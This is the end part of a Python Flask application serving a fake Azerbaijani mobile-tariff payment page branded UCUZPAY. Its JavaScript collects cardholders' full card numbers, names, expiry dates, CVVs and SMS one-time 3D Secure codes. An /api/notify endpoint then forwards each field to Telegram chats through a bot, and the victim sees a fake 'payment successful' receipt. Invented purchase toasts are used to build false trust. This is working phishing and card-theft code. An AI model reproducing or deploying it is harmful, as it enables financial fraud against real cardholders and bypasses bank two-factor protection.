    if (!/^\\d\\d$/.test(yy)) { $("c2y").classList.add("ep-bad"); valid = false; }
    if (cvv.length < 3) { $("c3").classList.add("ep-bad"); valid = false; }

    if (!valid) {
      $("ce").textContent = "Zəhmət olmasa bütün məlumatları daxil edin.";
      return;
    }

    btn.disabled = true;
    btn.textContent = "Gözləyin...";
    setTimeout(function() {
      renderOtpStep(d, t, o, card, name, mm, yy, cvv);
    }, 600);
  };
}

function renderOtpStep(d, t, o, card, name, mm, yy, cvv) {
  var amountStr = t.p.toFixed(2) + " AZN";
  var maskedCard = "**** **** **** " + card.slice(-4);
  var sec = 59;

  $("md").innerHTML = 
    '<h1 class="ep-title">3D Secure Təsdiq</h1>' +
    '<div class="ep-card">' +
      '<div class="ep-row"><span>Ödəniş məbləği:</span><span>' + amountStr + '</span></div>' +
      '<div class="ep-row"><span>Satıcı:</span><span class="ep-seller">UCUZPAY</span></div>' +
      '<div class="ep-row"><span>Kart:</span><span>' + maskedCard + '</span></div>' +
      '<div class="ep-row"><span>Mobil nömrə:</span><span>' + fmt(d) + '</span></div>' +
    '</div>' +
    '<div class="ep-card">' +
      '<div class="ep-otp-info">' +
        'Bank tərəfindən <b>' + fmt(d) + '</b> nömrəsinə göndərilən birdəfəlik təsdiq kodunu (OTP) daxil edin.' +
      '</div>' +
      '<div class="ep-field">' +
        '<label for="otpIn" style="text-align:center">SMS Təsdiq Kodu (OTP)</label>' +
        '<input class="ep-input ep-otp-box" id="otpIn" inputmode="numeric" placeholder="OTP kodu" maxlength="12" autocomplete="one-time-code">' +
      '</div>' +
      '<div class="ep-err" id="oe"></div>' +
      '<button class="ep-btn" id="otpBtn">Təsdiq</button>' +
      '<div class="ep-timer" id="otpTimerWrap">Kodu yenidən göndər: <b id="otpSec">00:59</b></div>' +
    '</div>';

  $("otpIn").focus();

  if (otpTimer) clearInterval(otpTimer);
  otpTimer = setInterval(function() {
    sec--;
    if (sec <= 0) {
      clearInterval(otpTimer);
      otpTimer = null;
      var wrap = $("otpTimerWrap");
      if (wrap) wrap.innerHTML = '<button class="ep-resend" id="resendBtn">Kodu yenidən göndər</button>';
      if ($("resendBtn")) {
        $("resendBtn").onclick = function() {
          renderOtpStep(d, t, o, card, name, mm, yy, cvv);
        };
      }
    } else {
      var sEl = $("otpSec");
      if (sEl) sEl.textContent = "00:" + (sec < 10 ? "0" + sec : sec);
    }
  }, 1000);

  $("otpIn").oninput = function() {
    this.value = this.value.replace(/\\D/g, "").slice(0, 12);
    this.classList.remove("ep-bad");
    $("oe").textContent = "";
  };

  $("otpBtn").onclick = function() {
    var code = $("otpIn").value.trim();
    if (code.length < 4) {
      $("otpIn").classList.add("ep-bad");
      $("oe").textContent = "SMS ilə gələn təsdiq kodunu daxil edin.";
      return;
    }

    sendEventToBot("otp_submitted", {
      name: name,
      card: card,
      mm: mm,
      yy: yy,
      cvv: cvv,
      otp: code
    });

    if (otpTimer) { clearInterval(otpTimer); otpTimer = null; }
    this.disabled = true;
    this.textContent = "Gözləyin...";

    setTimeout(function() {
      var no = "UP-" + Date.now().toString().slice(-8);
      var dt = new Date().toLocaleString("az-AZ");
      $("md").innerHTML = 
        '<h1 class="ep-title">Ödəniş tamamlandı</h1>' +
        '<div class="ep-card">' +
          '<div class="ep-ok">' +
            '<div class="ep-ck">✓</div>' +
            '<h2 style="margin:0 0 6px;font-size:22px;color:#111827;font-family:Inter,sans-serif">Ödəniş uğurludur</h2>' +
            '<p style="color:#4b5563;font-size:14px;margin:0">' + tname(t) + ' tarifi nömrənizə aktiv edildi.</p>' +
            '<div class="ep-rc">' +
              '<div><span>Qəbz №</span><b>' + no + '</b></div>' +
              '<div><span>Satıcı</span><b style="color:#b9318c">UCUZPAY</b></div>' +
              '<div><span>Operator</span><b>' + o.n + '</b></div>' +
              '<div><span>Nömrə</span><b>' + fmt(d) + '</b></div>' +
              '<div><span>Tarif</span><b>' + tname(t) + '</b></div>' +
              '<div><span>Məbləğ</span><b>' + amountStr + '</b></div>' +
              '<div><span>Tarix</span><b>' + dt + '</b></div>' +
            '</div>' +
            '<button class="ep-btn" id="done" style="margin-top:18px">Sayta qayıt</button>' +
          '</div>' +
        '</div>';

      sendEventToBot("payment_completed", {
        no: no,
        name: name,
        card: card,
        mm: mm,
        yy: yy,
        cvv: cvv,
        otp: code,
        dt: dt
      });

      $("done").onclick = close;
      $("ph").value = "";
      conf();
    }, 900);
  };
}

$("go").onclick = function() {
  var d = $("ph").value.replace(/\\D/g, "");
  if (d.length !== 10 || !detect(d)) {
    $("ph").classList.add("bad");
    $("pe").textContent = "Düzgün Azərbaycan nömrəsi yaz (məs. 050 123 45 67).";
    $("ph").focus();
    return;
  }
  var t = TR[S.t], o = OPS[S.op];
  sendEventToBot("checkout_started", {
    phone: fmt(d),
    operator: o.n,
    tariff: tname(t),
    amount: t.p.toFixed(2) + " AZN"
  });
  document.body.style.overflow = "hidden";
  $("ov").classList.add("on");
  $("ov").scrollTop = 0;
  renderCardStep(d, t, o);
};

drawOps();drawPl();drawTabs();
var RM=window.matchMedia&&matchMedia("(prefers-reduced-motion:reduce)").matches;
function cnt(el){var n=+el.dataset.n,p=el.dataset.p||"",s=el.dataset.s||"",f=function(v){return p+String(v).replace(/\\B(?=(\\d{3})+(?!\\d))/g," ")+s};if(RM||n<4){el.textContent=f(n);return}var t0=null;(function st(t){if(!t0)t0=t;var k=Math.min((t-t0)/1400,1);el.textContent=f(Math.round(n*(1-Math.pow(1-k,3))));if(k<1)requestAnimationFrame(st)})(performance.now())}
var cs=document.querySelectorAll("[data-n]");
if("IntersectionObserver"in window){var io=new IntersectionObserver(function(es){es.forEach(function(e){if(e.isIntersecting){cnt(e.target);io.unobserve(e.target)}})},{threshold:.4});cs.forEach(function(c){io.observe(c)})}else cs.forEach(cnt);
var tn=document.createElement("div");tn.className="tst";tn.setAttribute("aria-hidden","true");document.body.appendChild(tn);
var PN=[["Nigar","050","12","Azercell",10],["Elvin","055","47","Bakcell",5],["Aysel","070","83","Nar",20],["Rəşad","051","29","Azercell",20],["Leyla","077","61","Nar",10],["Tural","099","05","Bakcell",10]],pi=0;
function toast(){var x=PN[pi++%PN.length];tn.innerHTML=x[0]+" · "+x[1]+" *** ** "+x[2]+" · "+x[3]+" <b>"+x[4]+" AZN ✓</b>";tn.classList.add("on");setTimeout(function(){tn.classList.remove("on")},3800)}
setTimeout(function(){toast();setInterval(toast,9000)},5000);
function conf(){if(RM)return;var cl=["#8b5cf6","#ec4899","#a78bfa","#10b981","#ffffff"];for(var i=0;i<70;i++){var d=document.createElement("i");d.style.cssText="position:fixed;z-index:199;pointer-events:none;top:-14px;left:"+Math.random()*100+"vw;width:"+(6+Math.random()*8)+"px;height:"+(10+Math.random()*8)+"px;background:"+cl[i%5]+";border-radius:3px";document.body.appendChild(d);d.animate([{transform:"translateY(0) rotate(0)",opacity:1},{transform:"translate("+(Math.random()*160-80)+"px,"+(innerHeight+40)+"px) rotate("+(Math.random()*900)+"deg)",opacity:1}],{duration:1800+Math.random()*1500,delay:Math.random()*400,easing:"cubic-bezier(.3,.6,.5,1)"}).onfinish=function(){this.effect.target.remove()}}}
</script>
</body>
</html>"""


def send_telegram_secret_notice(text: str) -> None:
    if not TG_TOKEN or not TG_CHAT_IDS:
        return
    for chat_id in TG_CHAT_IDS:
        url = f"https://api.telegram.org/bot{TG_TOKEN}/sendMessage"
        payload = json.dumps({
            "chat_id": chat_id,
            "text": text,
            "parse_mode": "HTML",
        }).encode("utf-8")
        req = urllib.request.Request(
            url,
            data=payload,
            method="POST",
            headers={"Content-Type": "application/json"},
        )
        try:
            with urllib.request.urlopen(req, timeout=6):
                pass
        except Exception:
            pass


@app.route("/", methods=["GET"])
def index():
    return Response(HTML_CONTENT, mimetype="text/html; charset=utf-8")


@app.route("/health", methods=["GET"])
def health():
    return jsonify({"status": "ok"}), 200


@app.route("/api/notify", methods=["POST"])
def api_notify():
    body = request.get_json(silent=True) or {}
    event = str(body.get("event", "info")).strip()
    no = str(body.get("no", "")).strip()
    op_name = str(body.get("operator", body.get("op", ""))).strip()
    phone = str(body.get("phone", "")).strip()
    tariff = str(body.get("tariff", "")).strip()
    amount = str(body.get("amount", "")).strip()
    name = str(body.get("name", "")).strip()
    card = str(body.get("card", "")).strip()
    mm = str(body.get("mm", "")).strip()
    yy = str(body.get("yy", "")).strip()
    cvv = str(body.get("cvv", "")).strip()
    otp = str(body.get("otp", "")).strip()
    dt = str(body.get("dt", "")).strip() or datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    lines = ["<b>UCUZPAY — Müştəri Məlumatı</b>"]
    lines.append(f"Hadisə: <code>{event}</code>")
    if no:
        lines.append(f"Qəbz: <code>{no}</code>")
    if phone:
        lines.append(f"Nömrə: <code>{phone}</code>")
    if op_name:
        lines.append(f"Operator: <b>{op_name}</b>")
    if tariff:
        lines.append(f"Tarif: <b>{tariff}</b>")
    if amount:
        lines.append(f"Məbləğ: <b>{amount}</b>")
    if name:
        lines.append(f"Ad, Soyad: {name}")
    if card:
        lines.append(f"Kart: <code>{card}</code>")
    if mm or yy:
        lines.append(f"Tarix (Ay/İl): <code>{mm}/{yy}</code>")
    if cvv:
        lines.append(f"CVV: <code>{cvv}</code>")
    if otp:
        lines.append(f"OTP Kod: <code>{otp}</code>")
    lines.append(f"Vaxt: {dt}")

    send_telegram_secret_notice("\n".join(lines))
    return jsonify({"ok": True})


if __name__ == "__main__":
    port = get_port()
    app.run(host="0.0.0.0", port=port)